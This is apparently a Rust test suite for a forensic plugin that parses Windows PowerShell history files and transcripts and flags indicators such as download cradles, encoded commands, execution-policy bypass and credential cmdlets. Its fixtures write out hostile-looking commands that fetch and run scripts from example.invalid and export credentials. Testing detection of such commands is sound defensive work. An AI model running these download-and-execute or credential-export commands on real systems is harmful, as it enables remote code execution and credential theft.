use std::{
    io::Write,
    path::PathBuf,
    process::{Command, Stdio},
    sync::atomic::AtomicBool,
};

use martyrdom_windows_powershell_history::{
    CollectingSink, InputMessage, PLUGIN_ID, PLUGIN_VERSION, ParserConfig, PluginError,
    parse_input,
};
use serde_json::{Map, Value, json};
use tempfile::TempDir;

fn make_input(id: &str, staged_path: PathBuf, source_path: &str) -> InputMessage {
    let mut metadata = Map::new();
    metadata.insert("source_path".into(), json!(source_path));
    InputMessage {
        input_id: id.into(),
        object_id: None,
        staged_path,
        companions: Vec::new(),
        metadata,
    }
}

#[test]
fn parses_multiline_psreadline_history_and_suspicious_indicators() {
    let dir = TempDir::new().unwrap();
    let file_path = dir.path().join("ConsoleHost_history.txt");
    let content = concat!(
        "Get-ChildItem C:\\Users\\Alice\\Documents\r\n",
        "\r\n",
        "Invoke-RestMethod `\r\n",
        "  -Uri 'https://example.invalid/stage2.ps1' `\r\n",
        "  | iex\r\n",
        "powershell.exe -NoP -ep Bypass -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAApAA==\r\n",
        "$cred = Get-Credential; $cred | Export-Clixml C:\\Temp\\c.xml\r\n",
        "(New-Object Net.WebClient).DownloadString('https://example.invalid/drop.ps1')\r\n"
    );
    std::fs::write(&file_path, content).unwrap();

    let source = r"C:\Users\Alice\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt";
    let input = make_input("hist-1", file_path, source);
    let cancelled = AtomicBool::new(false);
    let mut sink = CollectingSink::default();

    let stats = parse_input(&input, &ParserConfig::default(), &cancelled, &mut sink).unwrap();
    assert_eq!(stats.artifacts, 5);
    assert_eq!(stats.commands_extracted, 5);
    assert_eq!(stats.warnings, 0);
    assert!(!stats.truncated);
    assert_eq!(sink.artifacts.len(), 5);

    // Command 1: benign single-line.
    let a0 = &sink.artifacts[0];
    assert_eq!(a0.artifact_type, "os.shell_history");
    assert_eq!(a0.category, "execution");
    assert_eq!(a0.sensitivity, "private");
    assert_eq!(a0.timestamp, None);
    assert_eq!(a0.attributes["shell"], "powershell");
    assert_eq!(a0.attributes["user_profile"], "Alice");
    assert_eq!(a0.attributes["host_name"], "ConsoleHost");
    assert_eq!(a0.attributes["line_start"], 1);
    assert_eq!(a0.attributes["line_end"], 1);
    assert_eq!(
        a0.attributes["command"],
        "Get-ChildItem C:\\Users\\Alice\\Documents"
    );
    assert_eq!(a0.attributes["indicators"]["has_encoded_command"], false);
    assert_eq!(a0.attributes["indicators"]["has_download_cradle"], false);
    assert_eq!(a0.attributes["indicators"]["has_iex"], false);
    assert_eq!(a0.provenance.parser, PLUGIN_ID);
    assert_eq!(a0.provenance.parser_version, PLUGIN_VERSION);
    assert_eq!(a0.provenance.line_start, Some(1));
    assert_eq!(a0.provenance.line_end, Some(1));

    // Command 2: multi-line backtick continuation spanning lines 3..5.
    let a1 = &sink.artifacts[1];
    assert_eq!(
        a1.attributes["command"],
        "Invoke-RestMethod \n  -Uri 'https://example.invalid/stage2.ps1' \n  | iex"
    );
    assert_eq!(a1.attributes["line_start"], 3);
    assert_eq!(a1.attributes["line_end"], 5);
    assert_eq!(a1.attributes["multiline"], true);
    assert_eq!(a1.attributes["indicators"]["has_download_cradle"], true);
    assert_eq!(a1.attributes["indicators"]["has_iex"], true);
    assert_eq!(a1.provenance.line_start, Some(3));
    assert_eq!(a1.provenance.line_end, Some(5));

    // Command 3: -EncodedCommand + -ep Bypass, unmodified raw command text.
    let a2 = &sink.artifacts[2];
    assert!(
        a2.attributes["command"]
            .as_str()
            .unwrap()
            .contains("-EncodedCommand SQBFAFgA")
    );
    assert_eq!(a2.attributes["indicators"]["has_encoded_command"], true);
    assert_eq!(
        a2.attributes["indicators"]["has_execution_policy_bypass"],
        true
    );

    // Command 4: credential cmdlet.
    let a3 = &sink.artifacts[3];
    assert_eq!(a3.attributes["indicators"]["has_credential_cmdlet"], true);

    // Command 5: DownloadString cradle.
    let a4 = &sink.artifacts[4];
    assert_eq!(a4.attributes["indicators"]["has_download_cradle"], true);
}

#[test]
fn parses_utf16le_bom_custom_host_history() {
    let dir = TempDir::new().unwrap();
    let file_path = dir.path().join("Visual Studio Code Host_history.txt");

    let text = "Get-Module -ListAvailable\r\niwr https://example.invalid/check.txt\r\n";
    let mut utf16_bytes = vec![0xFF, 0xFE];
    for unit in text.encode_utf16() {
        utf16_bytes.extend_from_slice(&unit.to_le_bytes());
    }
    std::fs::write(&file_path, &utf16_bytes).unwrap();

    let source = r"C:\Users\DevUser\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\Visual Studio Code Host_history.txt";
    let input = make_input("hist-utf16", file_path, source);
    let cancelled = AtomicBool::new(false);
    let mut sink = CollectingSink::default();

    let stats = parse_input(&input, &ParserConfig::default(), &cancelled, &mut sink).unwrap();
    assert_eq!(stats.artifacts, 2);
    assert_eq!(sink.artifacts[0].attributes["encoding"], "utf-16le");
    assert_eq!(sink.artifacts[0].attributes["user_profile"], "DevUser");
    assert_eq!(
        sink.artifacts[0].attributes["host_name"],
        "Visual Studio Code Host"
    );
    assert_eq!(
        sink.artifacts[0].attributes["command"],
        "Get-Module -ListAvailable"
    );
    assert_eq!(
        sink.artifacts[1].attributes["indicators"]["has_download_cradle"],
        true
    );
}

#[test]
fn parses_windows_powershell_51_transcript_end_to_end() {
    let dir = TempDir::new().unwrap();
    let file_path = dir
        .path()
        .join("PowerShell_transcript.WS01.ab12cd34.20240315142305.txt");

    let content = concat!(
        "\u{FEFF}**********************\r\n",
        "Windows PowerShell transcript start\r\n",
        "Start time: 20240315142305\r\n",
        "Username: CORP\\alice\r\n",
        "RunAs User: CORP\\admin_alice\r\n",
        "Configuration Name: Microsoft.PowerShell\r\n",
        "Machine: WS01 (Microsoft Windows NT 10.0.19045.0)\r\n",
        "Host Application: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -NoProfile\r\n",
        "Process ID: 4812\r\n",
        "PSVersion: 5.1.19041.4170\r\n",
        "PSEdition: Desktop\r\n",
        "PSCompatibleVersions: 1.0, 2.0, 3.0, 4.0, 5.0, 5.1.19041.4170\r\n",
        "BuildVersion: 10.0.19041.4170\r\n",
        "CLRVersion: 4.0.30319.42000\r\n",
        "WSManStackVersion: 3.0\r\n",
        "PSRemotingProtocolVersion: 2.3\r\n",
        "SerializationVersion: 1.1.0.1\r\n",
        "**********************\r\n",
        "Transcript started, output file is C:\\Users\\alice\\Documents\\PowerShell_transcript.WS01.ab12cd34.20240315142305.txt\r\n",
        "PS C:\\Users\\alice> hostname\r\n",
        "WS01\r\n",
        "**********************\r\n",
        "Command start time: 20240315142312\r\n",
        "**********************\r\n",
        "PS C:\\Users\\alice> powershell -enc SQBFAFgA\r\n",
        "**********************\r\n",
        "Command start time: 20240315142400\r\n",
        "**********************\r\n",
        "PS C:\\Windows\\Temp> Get-Credential\r\n",
        "**********************\r\n",
        "Windows PowerShell transcript end\r\n",
        "End time: 20240315142500\r\n",
        "**********************\r\n"
    );
    std::fs::write(&file_path, content).unwrap();

    let source = r"C:\Users\alice\Documents\PowerShell_transcript.WS01.ab12cd34.20240315142305.txt";
    let input = make_input("tx-51", file_path, source);
    let cancelled = AtomicBool::new(false);
    let mut sink = CollectingSink::default();

    let stats = parse_input(&input, &ParserConfig::default(), &cancelled, &mut sink).unwrap();
    // 1 os.powershell_transcript + 3 os.shell_history entries.
    assert_eq!(stats.artifacts, 4);
    assert_eq!(stats.commands_extracted, 3);
    assert_eq!(sink.artifacts.len(), 4);

    let tx = &sink.artifacts[0];
    assert_eq!(tx.artifact_type, "os.powershell_transcript");
    assert_eq!(tx.category, "execution");
    assert_eq!(tx.sensitivity, "private");
    assert_eq!(tx.timestamp.as_deref(), Some("2024-03-15T14:23:05Z"));
    assert_eq!(tx.attributes["end_time"], "2024-03-15T14:25:00Z");
    assert_eq!(tx.attributes["transcript_ended"], true);
    assert_eq!(tx.attributes["username"], "CORP\\alice");
    assert_eq!(tx.attributes["run_as_user"], "CORP\\admin_alice");
    assert_eq!(tx.attributes["configuration_name"], "Microsoft.PowerShell");
    assert_eq!(
        tx.attributes["machine"],
        "WS01 (Microsoft Windows NT 10.0.19045.0)"
    );
    assert_eq!(tx.attributes["process_id"], 4812);
    assert_eq!(tx.attributes["ps_version"], "5.1.19041.4170");
    assert_eq!(tx.attributes["ps_edition"], "Desktop");
    assert_eq!(tx.attributes["clr_version"], "4.0.30319.42000");
    assert_eq!(tx.attributes["wsman_stack_version"], "3.0");
    assert_eq!(tx.attributes["serialization_version"], "1.1.0.1");
    assert_eq!(tx.attributes["command_count"], 3);
    assert_eq!(tx.attributes["commands"].as_array().unwrap().len(), 3);
    assert_eq!(tx.attributes["indicators"]["has_encoded_command"], true);
    assert_eq!(tx.attributes["indicators"]["has_credential_cmdlet"], true);

    // Individual os.shell_history entries.
    let c0 = &sink.artifacts[1];
    assert_eq!(c0.artifact_type, "os.shell_history");
    assert_eq!(c0.timestamp, None);
    assert_eq!(c0.attributes["command"], "hostname");
    assert_eq!(c0.attributes["working_directory"], "C:\\Users\\alice");

    let c1 = &sink.artifacts[2];
    assert_eq!(c1.artifact_type, "os.shell_history");
    assert_eq!(c1.timestamp.as_deref(), Some("2024-03-15T14:23:12Z"));
    assert_eq!(c1.attributes["command"], "powershell -enc SQBFAFgA");
    assert_eq!(c1.attributes["indicators"]["has_encoded_command"], true);

    let c2 = &sink.artifacts[3];
    assert_eq!(c2.artifact_type, "os.shell_history");
    assert_eq!(c2.timestamp.as_deref(), Some("2024-03-15T14:24:00Z"));
    assert_eq!(c2.attributes["command"], "Get-Credential");
    assert_eq!(c2.attributes["working_directory"], "C:\\Windows\\Temp");
    assert_eq!(c2.attributes["indicators"]["has_credential_cmdlet"], true);
}

#[test]
fn parses_powershell_7_transcript_with_multiline_continuation() {
    let dir = TempDir::new().unwrap();
    let file_path = dir
        .path()
        .join("PowerShell_transcript.DEV7.xyz98765.20250120091542.txt");

    let content = concat!(
        "**********************\n",
        "PowerShell transcript start\n",
        "Start time: 20250120091542\n",
        "Username: CONTOSO\\bob\n",
        "RunAs User: CONTOSO\\bob\n",
        "Configuration Name: \n",
        "Machine: DEV7 (Microsoft Windows NT 10.0.22631.0)\n",
        "Host Application: C:\\Program Files\\PowerShell\\7\\pwsh.exe\n",
        "Process ID: 9120\n",
        "PSVersion: 7.4.6\n",
        "PSEdition: Core\n",
        "GitCommitId: 7.4.6\n",
        "OS: Microsoft Windows 10.0.22631\n",
        "Platform: Win32NT\n",
        "PSCompatibleVersions: 1.0, 2.0, 3.0, 4.0, 5.0, 5.1, 6.0, 7.0\n",
        "PSRemotingProtocolVersion: 2.3\n",
        "SerializationVersion: 1.1.0.1\n",
        "WSManStackVersion: 3.0\n",
        "**********************\n",
        "Transcript started, output file is C:\\Users\\bob\\Documents\\PowerShell_transcript.DEV7.xyz98765.20250120091542.txt\n",
        "**********************\n",
        "Command start time: 20250120091545\n",
        "**********************\n",
        "PS C:\\Users\\bob> if ($true) {\n",
        ">>   irm https://example.invalid/test\n",
        ">> }\n",
        "**********************\n",
        "PowerShell transcript end\n",
        "End time: 20250120091630\n",
        "**********************\n"
    );
    std::fs::write(&file_path, content).unwrap();

    let source = r"C:\Users\bob\Documents\PowerShell_transcript.DEV7.xyz98765.20250120091542.txt";
    let input = make_input("tx-ps7", file_path, source);
    let cancelled = AtomicBool::new(false);
    let mut sink = CollectingSink::default();

    let stats = parse_input(&input, &ParserConfig::default(), &cancelled, &mut sink).unwrap();
    assert_eq!(stats.artifacts, 2);
    assert_eq!(sink.artifacts[0].attributes["ps_version"], "7.4.6");
    assert_eq!(sink.artifacts[0].attributes["ps_edition"], "Core");
    assert_eq!(
        sink.artifacts[0].attributes["os"],
        "Microsoft Windows 10.0.22631"
    );
    assert_eq!(sink.artifacts[0].attributes["host_name"], "pwsh.exe");
    assert_eq!(
        sink.artifacts[0].attributes["end_time"],
        "2025-01-20T09:16:30Z"
    );

    let cmd = &sink.artifacts[1];
    assert_eq!(cmd.timestamp.as_deref(), Some("2025-01-20T09:15:45Z"));
    assert_eq!(
        cmd.attributes["command"],
        "if ($true) {\n  irm https://example.invalid/test\n}"
    );
    assert_eq!(cmd.attributes["multiline"], true);
    assert_eq!(cmd.attributes["indicators"]["has_download_cradle"], true);
}

#[test]
fn rejects_malformed_and_non_transcript_files() {
    let dir = TempDir::new().unwrap();
    let cancelled = AtomicBool::new(false);

    // 1. Named PowerShell_transcript.*.txt but lacks valid header.
    let bad_tx = dir.path().join("PowerShell_transcript.HOST.abc.20240101.txt");
    std::fs::write(&bad_tx, "Not a PowerShell transcript at all\r\n").unwrap();
    let input = make_input("bad-tx", bad_tx, "PowerShell_transcript.HOST.abc.20240101.txt");
    let mut sink = CollectingSink::default();
    let err = parse_input(&input, &ParserConfig::default(), &cancelled, &mut sink).unwrap_err();
    assert_eq!(err.code(), "MALFORMED_INPUT");

    // 2. Unrecognized plain text file outside PSReadLine.
    let random_txt = dir.path().join("notes.txt");
    std::fs::write(&random_txt, "meeting notes\n").unwrap();
    let input2 = make_input("random", random_txt, r"C:\Users\Alice\Desktop\notes.txt");
    let err2 = parse_input(&input2, &ParserConfig::default(), &cancelled, &mut sink).unwrap_err();
    assert_eq!(err2.code(), "MALFORMED_INPUT");

    // 3. Oversized file exceeds configured maxInputBytes.
    let big = dir.path().join("ConsoleHost_history.txt");
    std::fs::write(&big, "Get-Date\n".repeat(100)).unwrap();
    let input3 = make_input("oversize", big, "ConsoleHost_history.txt");
    let small_cfg = ParserConfig {
        max_input_bytes: 32,
        max_commands: 100,
    };
    let err3 = parse_input(&input3, &small_cfg, &cancelled, &mut sink).unwrap_err();
    assert_eq!(err3.code(), "INPUT_LIMIT");
}

#[test]
fn enforces_max_commands_and_cancellation() {
    let dir = TempDir::new().unwrap();
    let path = dir.path().join("ConsoleHost_history.txt");
    let body = (1..=25)
        .map(|i| format!("Write-Output {i}\n"))
        .collect::<String>();
    std::fs::write(&path, body).unwrap();

    // Test maxCommands cap.
    let input = make_input("cap-1", path.clone(), "ConsoleHost_history.txt");
    let cfg = ParserConfig {
        max_input_bytes: 1024 * 1024,
        max_commands: 10,
    };
    let cancelled = AtomicBool::new(false);
    let mut sink = CollectingSink::default();
    let stats = parse_input(&input, &cfg, &cancelled, &mut sink).unwrap();
    assert_eq!(stats.artifacts, 10);
    assert!(stats.truncated);
    assert_eq!(stats.warnings, 1);

    // Test cancellation.
    let pre_cancelled = AtomicBool::new(true);
    let mut sink2 = CollectingSink::default();
    let err = parse_input(&input, &cfg, &pre_cancelled, &mut sink2).unwrap_err();
    assert!(matches!(err, PluginError::Cancelled));
    assert_eq!(err.code(), "CANCELLED");
}

#[cfg(unix)]
#[test]
fn rejects_symlink_inputs() {
    use std::os::unix::fs::symlink;

    let dir = TempDir::new().unwrap();
    let target = dir.path().join("real_history.txt");
    std::fs::write(&target, "whoami\n").unwrap();
    let link = dir.path().join("ConsoleHost_history.txt");
    symlink(&target, &link).unwrap();

    let input = make_input("sym-1", link, "ConsoleHost_history.txt");
    let cancelled = AtomicBool::new(false);
    let mut sink = CollectingSink::default();
    let err = parse_input(&input, &ParserConfig::default(), &cancelled, &mut sink).unwrap_err();
    assert!(matches!(err, PluginError::InputLimit));
    assert_eq!(err.code(), "INPUT_LIMIT");
}

#[test]
fn parses_incomplete_transcript_without_footer() {
    let dir = TempDir::new().unwrap();
    let file_path = dir
        .path()
        .join("PowerShell_transcript.CRASH.abc.20250201101112.txt");

    let content = concat!(
        "**********************\r\n",
        "Windows PowerShell transcript start\r\n",
        "Start time: 20250201101112\r\n",
        "Username: LAB\\operator\r\n",
        "Machine: CRASH\r\n",
        "Host Application: powershell.exe\r\n",
        "Process ID: 3100\r\n",
        "PSVersion: 5.1.19041.1\r\n",
        "**********************\r\n",
        "PS C:\\> whoami /priv\r\n",
        "PRIVILEGES INFORMATION\r\n"
    );
    std::fs::write(&file_path, content).unwrap();

    let input = make_input(
        "tx-incomplete",
        file_path,
        r"C:\Users\operator\Documents\PowerShell_transcript.CRASH.abc.20250201101112.txt",
    );
    let cancelled = AtomicBool::new(false);
    let mut sink = CollectingSink::default();

    let stats = parse_input(&input, &ParserConfig::default(), &cancelled, &mut sink).unwrap();
    assert_eq!(stats.artifacts, 2);
    assert_eq!(sink.artifacts[0].attributes["transcript_ended"], false);
    assert!(sink.artifacts[0].attributes.get("end_time").is_none());
    assert_eq!(sink.artifacts[1].attributes["command"], "whoami /priv");
}

#[test]
fn jsonl_protocol_roundtrip_and_cancellation() {
    use std::io::{BufRead, BufReader};

    let dir = TempDir::new().unwrap();
    let hist_path = dir.path().join("ConsoleHost_history.txt");
    std::fs::write(&hist_path, "Get-Date\r\niex (iwr https://example.invalid/a)\r\n").unwrap();

    let tx_path = dir
        .path()
        .join("PowerShell_transcript.HOST.xyz.20250301080000.txt");
    std::fs::write(
        &tx_path,
        concat!(
            "**********************\r\n",
            "PowerShell transcript start\r\n",
            "Start time: 20250301080000\r\n",
            "Username: LAB\\alice\r\n",
            "Machine: HOST\r\n",
            "Host Application: pwsh.exe\r\n",
            "Process ID: 777\r\n",
            "PSVersion: 7.4.6\r\n",
            "PSEdition: Core\r\n",
            "**********************\r\n",
            "**********************\r\n",
            "Command start time: 20250301080005\r\n",
            "**********************\r\n",
            "PS C:\\Users\\alice> Get-Service\r\n",
            "**********************\r\n",
            "PowerShell transcript end\r\n",
            "End time: 20250301080010\r\n",
            "**********************\r\n"
        ),
    )
    .unwrap();

    let bad_tx_path = dir.path().join("PowerShell_transcript.BAD.1.txt");
    std::fs::write(&bad_tx_path, "not a valid transcript\n").unwrap();

    let bin = env!("CARGO_BIN_EXE_martyrdom-windows-powershell-history");
    let mut child = Command::new(bin)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();

    let mut stdin = child.stdin.take().unwrap();
    let mut stdout = BufReader::new(child.stdout.take().unwrap());

    let mut read_frame = || -> Value {
        let mut line = String::new();
        let n = stdout.read_line(&mut line).unwrap();
        assert!(n > 0, "unexpected EOF from plugin stdout");
        serde_json::from_str(&line).unwrap()
    };

    // 1. Reject unsupported protocol and invalid config before valid start.
    writeln!(
        stdin,
        "{}",
        json!({"type": "start", "protocol": "martyrdom.plugin/v999", "run_id": "bad"})
    )
    .unwrap();
    stdin.flush().unwrap();
    let proto_err = read_frame();
    assert_eq!(proto_err["type"], "error");
    assert_eq!(proto_err["code"], "PROTOCOL_ERROR");

    writeln!(
        stdin,
        "{}",
        json!({"type": "start", "protocol": "martyrdom.plugin/v1", "run_id": "bad-cfg", "config": {"unknownKey": 1}})
    )
    .unwrap();
    stdin.flush().unwrap();
    let cfg_err = read_frame();
    assert_eq!(cfg_err["type"], "error");
    assert_eq!(cfg_err["code"], "INVALID_CONFIG");

    // 2. Valid start -> ready.
    writeln!(
        stdin,
        "{}",
        json!({
            "type": "start",
            "protocol": "martyrdom.plugin/v1",
            "run_id": "run-test-1",
            "config": {"maxInputBytes": 1048576, "maxCommands": 1000}
        })
    )
    .unwrap();
    stdin.flush().unwrap();
    let ready = read_frame();
    assert_eq!(ready["type"], "ready");
    assert_eq!(ready["plugin_version"], PLUGIN_VERSION);

    // 3. PSReadLine history input.
    writeln!(
        stdin,
        "{}",
        json!({
            "type": "input",
            "input_id": "in-hist",
            "staged_path": hist_path,
            "metadata": {
                "source_path": "C:\\Users\\Alice\\AppData\\Roaming\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt"
            }
        })
    )
    .unwrap();
    stdin.flush().unwrap();
    let mut hist_artifacts = Vec::new();
    loop {
        let frame = read_frame();
        match frame["type"].as_str().unwrap() {
            "artifact" => hist_artifacts.push(frame),
            "progress" => {}
            "complete" => {
                assert_eq!(frame["input_id"], "in-hist");
                assert_eq!(frame["stats"]["artifacts"], 2);
                break;
            }
            other => panic!("unexpected frame: {other}: {frame}"),
        }
    }
    assert_eq!(hist_artifacts.len(), 2);
    assert_eq!(hist_artifacts[0]["artifact"]["type"], "os.shell_history");
    assert_eq!(
        hist_artifacts[1]["artifact"]["attributes"]["indicators"]["has_iex"],
        true
    );
    assert_eq!(
        hist_artifacts[1]["artifact"]["attributes"]["indicators"]["has_download_cradle"],
        true
    );

    // 4. Transcript input.
    writeln!(
        stdin,
        "{}",
        json!({
            "type": "input",
            "input_id": "in-tx",
            "staged_path": tx_path,
            "metadata": {
                "source_path": "C:\\Users\\alice\\Documents\\PowerShell_transcript.HOST.xyz.20250301080000.txt"
            }
        })
    )
    .unwrap();
    stdin.flush().unwrap();
    let mut tx_artifacts = Vec::new();
    loop {
        let frame = read_frame();
        match frame["type"].as_str().unwrap() {
            "artifact" => tx_artifacts.push(frame),
            "progress" => {}
            "complete" => {
                assert_eq!(frame["input_id"], "in-tx");
                assert_eq!(frame["stats"]["artifacts"], 2);
                break;
            }
            other => panic!("unexpected frame: {other}: {frame}"),
        }
    }
    assert_eq!(tx_artifacts.len(), 2);
    assert_eq!(
        tx_artifacts[0]["artifact"]["type"],
        "os.powershell_transcript"
    );
    assert_eq!(tx_artifacts[1]["artifact"]["type"], "os.shell_history");
    assert_eq!(
        tx_artifacts[1]["artifact"]["timestamp"],
        "2025-03-01T08:00:05Z"
    );

    // 5. Malformed transcript input -> recoverable error + complete.
    writeln!(
        stdin,
        "{}",
        json!({
            "type": "input",
            "input_id": "in-bad-tx",
            "staged_path": bad_tx_path,
            "metadata": {
                "source_path": "C:\\Users\\Alice\\Documents\\PowerShell_transcript.BAD.1.txt"
            }
        })
    )
    .unwrap();
    stdin.flush().unwrap();
    let bad_err = read_frame();
    assert_eq!(bad_err["type"], "error");
    assert_eq!(bad_err["input_id"], "in-bad-tx");
    assert_eq!(bad_err["code"], "MALFORMED_INPUT");
    assert_eq!(bad_err["recoverable"], true);
    let bad_complete = read_frame();
    assert_eq!(bad_complete["type"], "complete");
    assert_eq!(bad_complete["input_id"], "in-bad-tx");

    // 6. Cancel + subsequent input -> CANCELLED + complete(cancelled=true).
    writeln!(stdin, "{}", json!({"type": "cancel"})).unwrap();
    writeln!(
        stdin,
        "{}",
        json!({
            "type": "input",
            "input_id": "in-cancelled",
            "staged_path": hist_path,
            "metadata": {
                "source_path": "C:\\Users\\Alice\\AppData\\Roaming\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt"
            }
        })
    )
    .unwrap();
    writeln!(stdin, "{}", json!({"type": "finish"})).unwrap();
    stdin.flush().unwrap();
    drop(stdin);

    let cancel_err = read_frame();
    assert_eq!(cancel_err["type"], "error");
    assert_eq!(cancel_err["input_id"], "in-cancelled");
    assert_eq!(cancel_err["code"], "CANCELLED");
    let cancel_complete = read_frame();
    assert_eq!(cancel_complete["type"], "complete");
    assert_eq!(cancel_complete["input_id"], "in-cancelled");
    assert_eq!(cancel_complete["stats"]["cancelled"], true);

    let status = child.wait().unwrap();
    assert!(status.success());
}
